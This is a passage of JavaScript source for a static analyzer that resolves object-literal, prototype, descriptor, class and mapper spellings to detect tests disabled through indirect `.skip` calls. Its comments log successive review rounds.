          'hasOwnProperty', 'isPrototypeOf',
          'propertyIsEnumerable', 'toLocaleString',
          '__proto__'].includes(key)
        ? { truthy: true, nullish: false }
        : { truthy: false, nullish: true };
    if (!known) return null;
    if (op === '??=') return known.nullish;
    if (op === '||=') return !known.truthy;
    return known.truthy;
  };
  const mergeContainerEntries = (entryLists) => {
    const all = [];
    const byKey = new Map();
    for (const list of entryLists) {
      for (const entry of list) {
        if (entry.key === '__proto__') return null;
        all.push(entry);
        if (entry.logicalOp) {
          const decision = logicalDecision(
            entry.logicalOp, byKey.get(entry.key),
            entry.key);
          if (decision === true) {
            byKey.set(entry.key, entry);
          } else if (decision === null) {
            byKey.set(entry.key, {
              key: entry.key, unknown: true,
              value: null, inert: entry.inert,
              keyInert: true
            });
          }
          continue;
        }
        byKey.set(entry.key, entry);
      }
    }
    return { all, byKey };
  };

  // Round-30 متوسط: the literal-prototype sisters
  // round 29 left — a __proto__ literal carrying a
  // method, a descriptor whose value is an identity
  // arrow/function (Object.create(proto, {m: {value:
  // () => test}}), defineProperty/defineProperties
  // on a literal or a class prototype, assign onto
  // C.prototype), and an instance prototype read in
  // place (setPrototypeOf(new (class{}), {…}),
  // Object.create((class{…}).prototype),
  // Object.getPrototypeOf(new (class{…}))). One
  // entry reading for all of them: a definite entry
  // list in evaluation order, own entries after
  // prototype entries so the entry the runtime
  // selects is the one unwrapped, and every
  // non-selected entry inert before anything is
  // blanked. A computed/spread/unknown entry, a
  // non-literal descriptor, or a carrier aliased
  // through a variable/parameter stays the
  // documented dataflow bound.
  const identityInert = (parsed) => Boolean(parsed) &&
    parsed.extras.every((extra) => isInertExpr(extra)) &&
    (parsed.kind === 'return'
      ? isInertExpr(parsed.value)
      : parsed.yields.every((yielded) =>
          isInertExpr(yielded)));
  // A __proto__ data entry in an object literal is
  // the prototype setter, not an own property: its
  // literal entries sit under the own entries
  // (which win in either spelling order), and a
  // non-object value is the prototype itself
  // (({__proto__: test}).skip). A computed
  // ['__proto__'] key is an own property and is
  // never expanded here.
  const withProtoEntries = (entries) => {
    const protos = entries.filter((entry) =>
      entry.protoCandidate);
    if (protos.length === 0) return entries;
    if (protos.length > 1) return null;
    const proto = protos[0];
    const own = entries.filter((entry) =>
      entry !== proto);
    if (!proto.value) return null;
    const container = literalContainer(proto.value);
    if (container && container.kind === 'object') {
      const inner = withProtoEntries(container.entries);
      if (!inner) return null;
      // Round-32 متوسط 2: an own method's super
      // reads this prototype literal's entries;
      // a spread-copied entry keeps the home it
      // was defined in.
      for (const entry of inner) {
        entry.protoEntry = true;
      }
      for (const entry of own) {
        if (!entry.spreadEntry) {
          entry.superEntries = inner;
        }
      }
      return [...inner, ...own];
    }
    if (container) return null;
    const protoEntry = { key: undefined,
      protoValue: proto.value, value: null,
      inert: isInertExpr(proto.value),
      keyInert: true };
    for (const entry of own) {
      if (!entry.spreadEntry) {
        entry.superEntries = [protoEntry];
      }
    }
    return [...own, protoEntry];
  };
  // One descriptor ({value: () => test}, {get()
  // {return test;}}, {value: test}) as the entry
  // it defines. A setter-only descriptor reads as
  // undefined; a descriptor carrying anything this
  // cannot read inertly refuses whole.
  const descriptorEntry = (key, descriptorPart) => {
    const container = literalContainer(descriptorPart);
    if (!container || container.kind !== 'object' ||
        container.entries.some((entry) =>
          entry.unknown || entry.key === undefined)) {
      return null;
    }
    const byKey = new Map();
    for (const entry of container.entries) {
      byKey.set(entry.key, entry);
    }
    const known = ['value', 'get', 'set', 'writable',
      'enumerable', 'configurable'];
    if ([...byKey.keys()].some((k) =>
        !known.includes(k))) {
      return null;
    }
    const flagInert = ['writable', 'enumerable',
      'configurable'].every((k) => !byKey.has(k) ||
        (byKey.get(k).value &&
         literalScalar(byKey.get(k).value) !== null));
    if (!flagInert) return null;
    const valueEntry = byKey.get('value');
    const getEntry = byKey.get('get');
    const setEntry = byKey.get('set');
    if (valueEntry && (getEntry || setEntry)) {
      return null;
    }
    // A setter is never invoked by the read this
    // unwrap models, but blanking its body must
    // not hide disabling surface inside it.
    const setInert = !setEntry ||
      identityInert(setEntry.methodIdentity) ||
      (setEntry.value &&
       identityInert(functionValueIdentity(
         setEntry.value)));
    if (!setInert) return null;
    if (valueEntry) {
      if (!valueEntry.value) return null;
      const identity = functionValueIdentity(
        valueEntry.value);
      return { key, value: valueEntry.value,
        methodIdentity: identity, keyInert: true,
        inert: identity ? identityInert(identity)
          : isInertExpr(valueEntry.value) };
    }
    if (getEntry) {
      const parsed = getEntry.methodIdentity ||
        (getEntry.value
          ? functionValueIdentity(getEntry.value)
          : null);
      if (!parsed || parsed.kind !== 'return') {
        return null;
      }
      const identity = functionValueIdentity(
        parsed.value);
      return { key, value: parsed.value, getter: true,
        methodIdentity: identity, keyInert: true,
        inert: identityInert(parsed) };
    }
    return { key, setter: true,
      value: { text: '0', at: descriptorPart.at,
        replacementChar: '0' },
      keyInert: true, inert: true };
  };
  const descriptorEntries = (part) => {
    const container = literalContainer(part);
    if (!container || container.kind !== 'object') {
      return null;
    }
    const entries = [];
    for (const entry of container.entries) {
      if (entry.unknown || entry.key === undefined ||
          !entry.value || entry.keyInert === false) {
        return null;
      }
      const defined = descriptorEntry(entry.key,
        entry.value);
      if (!defined) return null;
      entries.push(defined);
    }
    return entries;
  };
  // A class member / assignment / descriptor entry
  // in the one entry shape the selection reads.
  const entryFromValue = (key, parsed, valuePart,
      at) => ({
    key,
    value: valuePart || null,
    methodIdentity: parsed || null,
    keyInert: true,
    inert: parsed ? identityInert(parsed)
      : valuePart ? isInertExpr(valuePart) : true
  });
  const entryFromMember = (member, info) => {
    if (member.kind === 'get') {
      return { key: member.key,
        value: member.parsed ? member.parsed.value
          : null,
        getter: true, methodIdentity: member.parsed &&
          member.parsed.kind === 'return'
          ? functionValueIdentity(member.parsed.value)
          : null,
        keyInert: true,
        inert: identityInert(member.parsed) };
    }
    if (member.kind === 'set') {
      return { key: member.key, setter: true,
        value: { text: '0', at: info.declAt,
          replacementChar: '0' },
        keyInert: true, inert: false };
    }
    if (member.kind === 'field' ||
        member.kind === 'staticAssign' ||
        member.kind === 'ctorAssign') {
      const entry = entryFromValue(member.key,
        member.parsed, member.valuePart, info.declAt);
      if (!entry.value) {
        entry.value = { text: '0', at: info.declAt,
          replacementChar: '0' };
      }
      if (member.logicalOp) {
        entry.logicalOp = member.logicalOp;
      }
      if (member.unknownValue) entry.unknown = true;
      return entry;
    }
    const entry = entryFromValue(member.key,
      member.parsed, null, info.declAt);
    entry.functionValue = true;
    return entry;
  };
  // The prototype entries a class/function carries
  // at a use: superclass first, then its own
  // methods/getters, static-block prototype
  // assignments, and top-level prototype
  // assignments/mutations in statement order; a
  // C.prototype = {…} replacement discards
  // everything before it, superclass included.
  const classProtoEntries = (info, declared, useAt,
      matches, skipChain) => {
    const { chain } = classChain(info, declared,
      matches);
    let entries = [];
    const readChain = skipChain
      ? chain.slice(skipChain) : chain;
    for (const entry of [...readChain].reverse()) {
      if (entry.info.hasComputed) return null;
      for (const member of entry.info.members) {
        if (member.isStatic ||
            member.key === undefined) {
          continue;
        }
        if (['method', 'generator', 'async', 'get',
            'set'].includes(member.kind)) {
          entries.push(entryFromMember(member,
            entry.info));
        } else if (member.kind === 'staticAssign') {
          entries.push(entryFromMember(member,
            entry.info));
        }
      }
      if (entry.declared && entry.info.name) {
        const assignments = classAssignments(
          entry.info.name, matches).filter(
          (assignment) => assignment.topLevel &&
            !assignment.isStatic &&
            assignment.start >= entry.info.end &&
            assignment.end <= useAt);
        for (const assignment of assignments) {
          if (assignment.key === undefined) {
            return null;
          }
          if (assignment.protoReplace) {
            const replaced = withProtoEntries(
              assignment.entries);
            if (!replaced) return null;
            entries = [...replaced];
          } else if (assignment.key !== 'prototype') {
            const made = entryFromValue(
              assignment.key, assignment.parsed,
              assignment.valuePart, assignment.start);
            if (assignment.logicalOp) {
              made.logicalOp = assignment.logicalOp;
            }
            if (assignment.unknownValue) {
              made.unknown = true;
            }
            entries.push(made);
          }
        }
      }
    }
    return entries;
  };
  // The own entries an instance carries: fields
  // and modelled constructor assignments, the
  // superclass's first, a constructor return
  // object replacing the instance whole. An
  // unmodelled constructor or an unresolved
  // superclass could plant any own key and
  // refuses.
  const classOwnEntries = (info, declared, useAt,
      matches) => {
    const { chain, unresolved } = classChain(info,
      declared, matches);
    if (unresolved) return null;
    if (chain.some((entry) =>
        entry.info.hasComputed ||
        (entry.info.hasConstructor &&
         !(entry.info.ctor &&
           entry.info.ctor.modelled)))) {
      return null;
    }
    const first = chain[0];
    if (first.info.ctor &&
        first.info.ctor.returnEntries) {
      return withProtoEntries(
        first.info.ctor.returnEntries);
    }
    if (chain.slice(1).some((entry) =>
        entry.info.ctor &&
        entry.info.ctor.returnEntries)) {
      return null;
    }
    const entries = [];
    for (const entry of [...chain].reverse()) {
      for (const member of entry.info.members) {
        if (!member.isStatic &&
            member.kind === 'field' &&
            member.key !== undefined) {
          entries.push(entryFromMember(member,
            entry.info));
        }
      }
      if (entry.info.ctor) {
        for (const assign of entry.info.ctor.assigns) {
          const made = entryFromValue(assign.key,
            assign.parsed, assign.valuePart,
            entry.info.declAt);
          if (assign.logicalOp) {
            made.logicalOp = assign.logicalOp;
          }
          if (assign.unknownValue) made.unknown = true;
          entries.push(made);
        }
      }
    }
    return entries;
  };
  const classInstanceEntries = (info, declared,
      useAt, matches) => {
    const own = classOwnEntries(info, declared,
      useAt, matches);
    if (!own) return null;
    if (info.ctor && info.ctor.returnEntries) {
      return own;
    }
    const proto = classProtoEntries(info, declared,
      useAt, matches);
    return proto ? [...proto, ...own] : null;
  };
  // A class/function expression or declaration
  // named by a part: (class{…}), class{…} in
  // extends position aside, a declared name, and
  // the instance/prototype spellings of each.
  // Returns {info, declared, kind} where kind is
  // 'class', 'instance' or 'prototype', or null.
  const classPartInfo = (part, matches) => {
    let trimmed = part.text.trim();
    let lead = part.text.length -
      part.text.trimStart().length;
    let baseAt = part.at + lead;
    while (trimmed[0] === '(' &&
        isWholeWrapped(trimmed)) {
      part = { text: trimmed.slice(1, -1),
        at: baseAt + 1 };
      trimmed = part.text.trim();
      lead = part.text.length -
        part.text.trimStart().length;
      baseAt = part.at + lead;
    }
    if (trimmed[0] === '(') {
      // (class{…}).prototype: a grouped class with
      // a prototype suffix.
      const close = matches.get(baseAt);
      if (close !== undefined &&
          /^\s*(?:\?\.\s*|\.\s*)prototype\s*$/
            .test(text.slice(close + 1,
              baseAt + trimmed.length))) {
        const inner = classPartInfo({
          text: text.slice(baseAt + 1, close),
          at: baseAt + 1
        }, matches);
        return inner && inner.kind === 'class'
          ? { info: inner.info,
              declared: inner.declared,
              kind: 'prototype' }
          : null;
      }
    }
    const protoSuffix = (info, declared, endAt) => {
      const suffix = text.slice(endAt,
        baseAt + trimmed.length);
      if (/^\s*(?:\?\.\s*|\.\s*)prototype\s*$/
          .test(suffix)) {
        return { info, declared, kind: 'prototype' };
      }
      return suffix.trim() === ''
        ? { info, declared, kind: 'class' } : null;
    };
    if (/^class(?![\w$])/.test(trimmed)) {
      const info = parseClassAt(baseAt, matches);
      return info
        ? protoSuffix(info, false, info.end) : null;
    }
    const newHead = /^new\s+/.exec(trimmed);
    if (newHead) {
      const restAt = baseAt + newHead[0].length;
      const rest = trimmed.slice(newHead[0].length);
      if (rest[0] === '(') {
        let classAt = restAt + 1;
        while (classAt < text.length &&
            /\s/.test(text[classAt])) {
          classAt++;
        }
        const info = parseClassAt(classAt, matches);
        if (!info) return null;
        let cursor = info.end;
        while (cursor < text.length &&
            /\s/.test(text[cursor])) {
          cursor++;
        }
        if (text[cursor] !== ')') return null;
        // new (class{}) with no argument list is
        // the same construction.
        if (cursor + 1 === baseAt + trimmed.length) {
          return { info, declared: false,
            kind: 'instance' };
        }
        const ctorCall = callArgsAfter(cursor + 1,
          matches);
        if (!ctorCall ||
            ctorCall.end !== baseAt + trimmed.length ||
            !ctorCall.args.every((arg) =>
              isInertExpr(arg))) {
          return null;
        }
        return { info, declared: false,
          kind: 'instance' };
      }
      const nameHead =
        /^([A-Za-z_$][\w$]*)/.exec(rest);
      if (!nameHead) return null;
      const decls = classDeclarations()
        .get(nameHead[1]);
      if (!decls || decls.length !== 1) return null;
      if (rest.trim() === nameHead[1]) {
        return { info: decls[0], declared: true,
          kind: 'instance' };
      }
      const ctorHead =
        /^([A-Za-z_$][\w$]*)\s*\(/.exec(rest);
      if (!ctorHead) return null;
      const ctorCall = callArgsAfter(
        restAt + ctorHead[0].length - 1, matches);
      if (!ctorCall ||
          ctorCall.end !== baseAt + trimmed.length ||
          !ctorCall.args.every((arg) =>
            isInertExpr(arg))) {
        return null;
      }
      return { info: decls[0], declared: true,
        kind: 'instance' };
    }
    const nameHead = /^([A-Za-z_$][\w$]*)/.exec(trimmed);
    if (nameHead) {
      const decls = classDeclarations()
        .get(nameHead[1]);
      if (!decls || decls.length !== 1) return null;
      return protoSuffix(decls[0], true,
        baseAt + nameHead[0].length);
    }
    return null;
  };
  // The entries a literal target/prototype part
  // carries in place: an object literal (its
  // __proto__ entries under its own), Object
  // .prototype (none), a class prototype, an
  // instance, or an Object.create of those with
  // descriptors. Anything else is dataflow.
  const targetEntriesFor = (part, useAt, matches,
      selectionKey) => {
    const trimmed = part.text.trim();
    const container = literalContainer(part);
    if (container) {
      if (container.kind !== 'object') return null;
      return withProtoEntries(container.entries);
    }
    if (/^(?:(?:globalThis|global)\s*(?:\?\.\s*|\.\s*))?Object\s*(?:\?\.\s*|\.\s*)prototype$/
        .test(trimmed)) {
      return [];
    }
    const scalar = literalScalar(part);
    if (scalar && (scalar.kind === 'null' ||
        scalar.kind === 'undefined')) {
      return [];
    }
    const objectHead =
      /^(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Object(?![\w$])/
        .exec(trimmed);
    if (objectHead) {
      if (!objectHead[1] && isDeclaredName('Object')) {
        return null;
      }
      const lead = part.text.length -
        part.text.trimStart().length;
      const member = memberNameAfter(
        part.at + lead + objectHead[0].length,
        matches);
      if (!member || member.name !== 'create') {
        return null;
      }
      const call = callArgsAfter(member.end, matches);
      if (!call || call.args.length === 0 ||
          call.end !== part.at +
            part.text.trimEnd().length) {
        return null;
      }
      const proto = targetEntriesFor(call.args[0],
        useAt, matches, selectionKey);
      if (!proto) return null;
      if (call.args.length === 1) return proto;
      const defined = descriptorEntries(call.args[1]);
      if (!defined ||
          !call.args.slice(2).every((arg) =>
            isInertExpr(arg))) {
        return null;
      }
      return [...proto, ...defined];
    }
    const classPart = classPartInfo(part, matches);
    if (!classPart) return null;
    if (classPart.declared && selectionKey !==
        undefined && !classDeclUseOk(classPart.info,
          selectionKey, useAt, false, matches)) {
      return null;
    }
    if (classPart.kind === 'prototype') {
      return classProtoEntries(classPart.info,
        classPart.declared, useAt, matches);
    }
    if (classPart.kind === 'instance') {
      return classInstanceEntries(classPart.info,
        classPart.declared, useAt, matches);
    }
    return null;
  };
  // The own entries of a setPrototypeOf target:
  // its prototype is being replaced, so only own
  // entries survive under the new prototype.
  const ownEntriesFor = (part, useAt, matches,
      selectionKey) => {
    const container = literalContainer(part);
    if (container) {
      if (container.kind !== 'object') return null;
      return container.entries.filter((entry) =>
        !entry.protoCandidate);
    }
    const classPart = classPartInfo(part, matches);
    if (!classPart) return null;
    if (classPart.declared && selectionKey !==
        undefined && !classDeclUseOk(classPart.info,
          selectionKey, useAt, false, matches)) {
      return null;
    }
    if (classPart.kind === 'instance') {
      return classOwnEntries(classPart.info,
        classPart.declared, useAt, matches);
    }
    if (classPart.kind === 'prototype') {
      return classProtoEntries(classPart.info,
        classPart.declared, useAt, matches);
    }
    return null;
  };

  const selectedContainerEdit = (startAt, selEnd,
      selected, all) => {
    if (!selected || !selected.value ||
        selected.keyInert === false) {
      return null;
    }
    for (const entry of all) {
      if (entry !== selected && !entry.inert) {
        return null;
      }
    }
    const span = keepSpan(selected.value);
    if (span.start < startAt || span.end > selEnd) {
      // The value sits in a declaration before the
      // use (a declared class prototype entry):
      // spell it at the use site instead of keeping
      // a span the edit does not cover.
      const spelled = spellValueEdit(startAt, selEnd,
        { ...span, part: selected.value });
      if (spelled) return spelled;
      if (selected.value.replacementChar) {
        return { start: startAt, end: selEnd,
          keepStart: selEnd, keepEnd: selEnd,
          replacements: [{ at: startAt,
            char: selected.value.replacementChar }] };
      }
      return null;
    }
    const edit = { start: startAt, end: selEnd,
      keepStart: span.start, keepEnd: span.end };
    if (selected.value.replacementChar) {
      edit.replacements = [
        { at: span.start,
          char: selected.value.replacementChar }
      ];
    } else if (!isKeepable(selected.value)) {
      edit.replacements = [
        { at: startAt, char: '(' },
        { at: selEnd - 1, char: ')' }
      ];
    }
    return edit;
  };
  const keySelectionEdit = (startAt, pos, matches,
      merged) => {
    const member = memberNameAfter(pos, matches);
    if (!member) return null;
    if (!merged.byKey.has(member.name)) {
      // ({__proto__: test}).skip: no own/proto entry
      // carries the key, so the read lands on the
      // prototype value itself, left standing
      // before the member that follows it.
      const proto = merged.all.find((entry) =>
        entry.protoValue);
      if (!proto ||
          merged.all.some((entry) => entry.unknown) ||
          merged.all.some((entry) =>
            entry !== proto && !entry.inert)) {
        return null;
      }
      const span = keepSpan(proto.protoValue);
      if (span.start < startAt || span.end > pos) {
        return spellValueEdit(startAt, pos,
          { ...span, part: proto.protoValue });
      }
      return editKeeping(startAt, pos,
        { ...span, part: proto.protoValue,
          wrap: !isKeepable(proto.protoValue) });
    }
    const selected = merged.byKey.get(member.name);
    if (selected.methodIdentity) {
      // Object.assign({}, {m(){return test;}}).m()
      // .skip: the container kin of the object
      // literal method identity.
      if (selected.keyInert === false ||
          merged.all.some((entry) =>
            entry !== selected && !entry.inert)) {
        return null;
      }
      const identityEdit = identityCallEdit(startAt,
        member.end, selected.methodIdentity, matches,
        awaitedBefore(startAt),
        (parsed, awaited) => resolveObjectThisSpan(
          parsed.value, merged.all, awaited, 0,
          matches, selected.superEntries));
      if (identityEdit || !selected.value) {
        return identityEdit;
      }
    }
    const selectedParam = selected.paramIdentity ||
      (selected.value &&
        identityParam(selected.value));
    if (selectedParam) {
      if (selected.keyInert === false ||
          merged.all.some((entry) =>
            entry !== selected && !entry.inert)) {
        return null;
      }
      const paramEdit = identityParamCallEdit(
        startAt, member.end, selectedParam, matches,
        awaitedBefore(startAt));
      if (paramEdit || !selected.value) {
        return paramEdit;
      }
    }
    if (selected.getter && selected.value &&
        selected.keyInert !== false &&
        !merged.all.some((entry) =>
          entry !== selected && !entry.inert)) {
      const awaited = awaitedBefore(startAt);
      const inner = resolveObjectThisSpan(
        selected.value, merged.all, awaited, 0,
        matches, selected.superEntries);
      if (inner) {
        if (inner.asyncPending && !awaited) {
          return null;
        }
        const span = expandAwaitParens(startAt, {
          end: member.end, async: inner.asyncPending,
          awaited });
        if (inner.span.start < span.start ||
            inner.span.end > span.end) {
          return spellValueEdit(span.start, span.end,
            inner.span);
        }
        return editKeeping(span.start, span.end,
          inner.span);
      }
    }
    return selectedContainerEdit(startAt, member.end,
      selected, merged.all);
  };
  // The [key, value] pairs of a fromEntries/Map
  // argument: an array literal of pair literals (a
  // new Map(…) argument for fromEntries likewise),
  // each key a literal scalar. Null when a pair or
  // key is no literal — which entry it carries is
  // then dataflow.
  const pairEntries = (argPart, matches) => {
    let listPart = argPart;
    const trimmed = argPart.text.trim();
    const mapHead = /^new\s+(?:(?:globalThis|global)\s*(?:\?\.\s*|\.\s*))?Map(?![\w$])/
      .exec(trimmed);
    if (mapHead) {
      const lead = argPart.text.length -
        argPart.text.trimStart().length;
      const call = callArgsAfter(
        argPart.at + lead + mapHead[0].length, matches);
      if (!call || call.args.length !== 1 ||
          call.end !== argPart.at +
            argPart.text.trimEnd().length) {
        return null;
      }
      listPart = call.args[0];
    }
    const container = literalContainer(listPart);
    if (!container || container.kind !== 'array') {
      return null;
    }
    const parts = expandParts(container.parts, 0);
    if (!parts) return null;
    const pairs = [];
    for (const part of parts) {
      if (isHole(part)) return null;
      const scalar = literalScalar(part);
      if (scalar && scalar.kind === 'string') {
        // A string pair: '0x' carries key '0', value
        // 'x' — a throwing synthetic stands for it.
        if (scalar.value.length < 1) return null;
        pairs.push({
          keyScalar: { kind: 'string',
            value: scalar.value[0] },
          value: { text: '0', at: part.at,
            replacementChar: '0' },
          inert: true, keyInert: true
        });
        continue;
      }
      const pair = literalContainer(part);
      if (!pair) return null;
      const read = containerEntries(pair, 0);
      if (!read) return null;
      const byKey = new Map(read.entries
        .map((e) => [e.key, e]));
      const keyEntry = byKey.get('0');
      const valueEntry = byKey.get('1');
      const keyScalar = keyEntry && keyEntry.value
        ? literalScalar(keyEntry.value) : null;
      if (!keyScalar) return null;
      const extraInert = read.entries.every((e) =>
        e === keyEntry || e === valueEntry || e.inert);
      const value = valueEntry && valueEntry.value
        ? valueEntry.value
        : { text: '0', at: part.at,
            replacementChar: '0' };
      pairs.push({ keyScalar, value, keyInert: true,
        inert: extraInert &&
          (!valueEntry || isInertExpr(value)) });
    }
    return pairs;
  };

  // Round-30 مشتبه راكب: a mapper judged only in
  // its literal identity / literal-key spelling —
  // Array.fromAsync([test], x => x) awaited and
  // Object.groupBy([test], x => 'a').a[0] — never
  // callback extraction in general: a mapper
  // returning anything else (x => test, x => x.a,
  // a computed key) stays the documented bound.
  // Round-31 متوسط: the identity mapper in its
  // async spelling (async x => x, async (x) => (x),
  // async function(x) { return x; }) — fromAsync
  // awaits each mapped element, so it selects the
  // element itself exactly as x => x does. The
  // literal-key mapper stays synchronous-only: an
  // async groupBy key is a Promise object key, so
  // Object.groupBy([test], async x => 'a').a is
  // undefined and throws, never a disable.
  const mapperParts = (part, allowAsync) => {
    // No trimEnd: trailing spaces may be a blanked
    // string literal (x => 'a' strips to x =>   ).
    let trimmed = part.text.trimStart();
    const lead = part.text.length -
      part.text.trimStart().length;
    let baseAt = part.at + lead;
    // Round-33 متوسط: grouping parens around the
    // literal function itself (((s, ...v) => v[0]),
    // ((async x => x))) are the same function; the
    // parameter parens of (x) => x are no grouping
    // (the whole text is not wrapped).
    for (;;) {
      const whole = trimmed.trim();
      if (whole[0] !== '(' ||
          !isWholeWrapped(whole)) {
        break;
      }
      baseAt += trimmed.indexOf('(') + 1;
      trimmed = whole.slice(1, -1);
      const innerLead = trimmed.length -
        trimmed.trimStart().length;
      baseAt += innerLead;
      trimmed = trimmed.trimStart();
    }
    let isAsync = false;
    if (/^async(?![\w$])/.test(trimmed) &&
        !/^async\s*=>/.test(trimmed)) {
      if (!allowAsync) return null;
      const asyncHead =
        /^async\s+(?=(?:function(?![\w$*])|(?:\([^)]*\)|[A-Za-z_$][\w$]*)\s*=>))/
          .exec(trimmed) ||
        /^async(?=\s*\([^)]*\)\s*=>)/.exec(trimmed);
      if (!asyncHead) return null;
      isAsync = true;
      trimmed = trimmed.slice(asyncHead[0].length);
      baseAt += asyncHead[0].length;
    }
    // A block body whose statements before the
    // return are inert (m(s, ...v) { 0; return
    // v[0]; }) returns the same value; a statement
    // that is not inert refuses, exactly as in
    // parseIdentityFunction. Round-34: a plain
    // destructuring declaration from one identifier
    // ({ const [x] = v; return x; }, the {0: x}
    // spelling alike) binds x to v[0] in place, so
    // the return reads with that selection spelled
    // out and identityParam below judges it exactly
    // as the v[0] body; a default, a nested pattern
    // or a non-identifier source refuses here, and
    // a plain alias declaration (const x = v[0])
    // stays the documented variable bound.
    const readBlock = (bodyText, bodyBase) => {
      const extras = [];
      const bound = new Map();
      for (const statement of
          splitStatements(bodyText, bodyBase)) {
        const ret = /^\s*return(?![\w$])\s*/
          .exec(statement.text);
        if (ret) {
          let expr = statement.text
            .slice(ret[0].length);
          for (const [name, value] of bound) {
            expr = expr.replace(new RegExp(
              '(^|[^\\w$.]|\\.\\.\\.)' +
              name.replace(/\$/g, '\\$') +
              '(?![\\w$])', 'g'),
              (match, prefix) =>
                prefix + '(' + value + ')');
          }
          return { extras, body: {
            text: expr,
            at: statement.at + ret[0].length } };
        }
        const decl = /^\s*(?:const|let|var)\s+([[{][\s\S]*[\]}])\s*=\s*([A-Za-z_$][\w$]*)\s*$/
          .exec(statement.text);
        if (decl && !bound.has(decl[2])) {
          const pattern = decl[1].trim();
          const source = decl[2];
          const inner = pattern.slice(1, -1);
          const elements = inner.trim() === ''
            ? [] : splitParts(inner, 0);
          let ok = elements.length > 0;
          for (let k = 0; k < elements.length && ok;
               k++) {
            const item = elements[k].text.trim();
            if (item === '') continue;
            let name = null;
            let at = null;
            if (pattern[0] === '[') {
              const restEl =
                /^\.\.\.\s*([A-Za-z_$][\w$]*)$/
                  .exec(item);
              if (restEl) {
                name = restEl[1];
                at = source + '.slice(' + k + ')';
              } else if (/^[A-Za-z_$][\w$]*$/
                  .test(item)) {
                name = item;
                at = source + '[' + k + ']';
              }
            } else {
              const prop = /^(?:(\d+)|'(\d+)'|"(\d+)")\s*:\s*([A-Za-z_$][\w$]*)$/
                .exec(item);
              if (prop) {
                name = prop[4];
                at = source + '[' +
                  (prop[1] ?? prop[2] ?? prop[3]) + ']';
              }
            }
            if (!name || bound.has(name)) {
              ok = false;
            } else {
              bound.set(name, at);
            }
          }
          if (ok) {
            extras.push(statement);
            continue;
          }
          return null;
        }
        if (!isInertExpr(statement)) return null;
        extras.push(statement);
      }
      return null;
    };
    let params = null;
    let body = null;
    let extras = [];
    let isFunction = false;
    const fn = /^function\s*(?:[A-Za-z_$][\w$]*)?\s*\(([^)]*)\)\s*\{([\s\S]*)\}\s*$/
      .exec(trimmed);
    if (fn) {
      isFunction = true;
      params = fn[1];
      const read = readBlock(fn[2],
        baseAt + trimmed.indexOf(fn[2]));
      if (!read) return null;
      body = read.body;
      extras = read.extras;
    } else {
      const arrow =
        /^(?:\(([^)]*)\)|([A-Za-z_$][\w$]*))\s*=>/
          .exec(trimmed);
      if (!arrow) return null;
      params = arrow[1] !== undefined
        ? arrow[1] : arrow[2];
      let rest = trimmed.slice(arrow[0].length);
      let bodyAt = baseAt + arrow[0].length;
      const restLead = rest.length -
        rest.trimStart().length;
      if (rest.trimStart().startsWith('{') &&
          isWholeWrapped(rest.trim())) {
        rest = rest.trim();
        bodyAt += restLead;
        const read = readBlock(rest.slice(1, -1),
          bodyAt + 1);
        if (!read) return null;
        body = read.body;
        extras = read.extras;
      } else {
        body = { text: rest, at: bodyAt };
      }
    }
    // Round-33 متوسط: the parameter list with its
    // argument positions — plain names, one final
    // rest name, or a final rest array pattern
    // (...[v] binds the first rest argument). A
    // default/destructuring parameter or a
    // duplicate name refuses, as before. `names`
    // keeps only the plain names, so the identity
    // mapper still reads names[0] as the first
    // plain parameter and never the rest array.
    const paramTexts = params.trim() === ''
      ? [] : splitParts(params, 0)
          .map((entry) => entry.text.trim());
    const names = [];
    const paramIndex = new Map();
    const seen = new Set();
    let restName = null;
    let restIndex = -1;
    for (let i = 0; i < paramTexts.length; i++) {
      const entry = paramTexts[i];
      if (entry.startsWith('...')) {
        if (i !== paramTexts.length - 1) return null;
        restIndex = i;
        const restPart = entry.slice(3).trim();
        if (/^[A-Za-z_$][\w$]*$/.test(restPart)) {
          if (seen.has(restPart)) return null;
          seen.add(restPart);
          restName = restPart;
        } else if (restPart[0] === '[' &&
            isWholeWrapped(restPart)) {
          const elements = splitParts(
            restPart.slice(1, -1), 0);
          for (let k = 0; k < elements.length; k++) {
            const name = elements[k].text.trim();
            if (name === '') continue;
            if (!/^[A-Za-z_$][\w$]*$/.test(name) ||
                seen.has(name)) {
              return null;
            }
            seen.add(name);
            paramIndex.set(name, i + k);
          }
        } else {
          return null;
        }
      } else if (/^[A-Za-z_$][\w$]*$/.test(entry)) {
        if (seen.has(entry)) return null;
        seen.add(entry);
        names.push(entry);
        paramIndex.set(entry, i);
      } else {
        return null;
      }
    }
    return { names, paramIndex, restName, restIndex,
      body, extras, async: isAsync, isFunction };
  };
  const identityMapper = (part) => {
    const mapper = mapperParts(part, true);
    if (!mapper || mapper.names.length === 0 ||
        mapper.paramIndex.get(mapper.names[0]) !== 0) {
      return false;
    }
    let body = mapper.body.text.trim();
    while (body[0] === '(' && isWholeWrapped(body)) {
      body = body.slice(1, -1).trim();
    }
    return body === mapper.names[0];
  };
  // Round-32 متوسط 2: a literal function returning
  // one of its own parameters — ((x) => x),
  // (function(x) { return x; }), a method
  // m(x) { return x; } — is the identity on the
  // argument in that position, so its direct call
  // and its .call/.apply/.bind spellings select
  // that argument exactly as [test][0] selects its
  // element: ((x) => x).apply(null, [test]).skip
  // disabled a test while .call/.bind were read
  // and .apply passed. parseIdentityFunction
  // refuses a parameter reference (the value is
  // the argument, not a literal), so the parameter
  // position is read here and resolved against the
  // literal argument list at the call site; a
  // destructuring/default parameter, a duplicate
  // name, or a body returning anything else stays
  // the documented parameter bound. Round-33
  // متوسط: the same selection through a rest
  // parameter ((s, ...v) => v[0], v.at(0),
  // v.at(-1) from the end, a ...[v] pattern) or
  // arguments[k] in a function/method — which is
  // what a tagged template returning its
  // interpolation is, once the tag call's
  // argument list (strings, then the
  // interpolations) is read at the call site. The
  // rest array itself ((s, ...v) => v) and a
  // plain parameter's property ((s, v) => v[0],
  // the interpolation's own [0]) select no
  // argument and refuse. Round-34: the same
  // selection spelled inside the tag body by a
  // non-index form (v.pop(), v[0] ?? foo,
  // Object(v[0]), a destructured body, …) reads
  // at the width of the direct rest reader, in
  // identityParam below.
  const identityParam = (part) => {
    if (!part) return null;
    const mapper = mapperParts(part, true);
    if (!mapper) return null;
    const indexPart = (inner) => ({
      text: inner,
      // A spelled literal reads as itself; the
      // body text may be a destructuring rewrite
      // ((v[0]) for return x) whose offsets no
      // longer line up with the source, so a
      // spelled literal is pointed past the end
      // instead of into the template that follows.
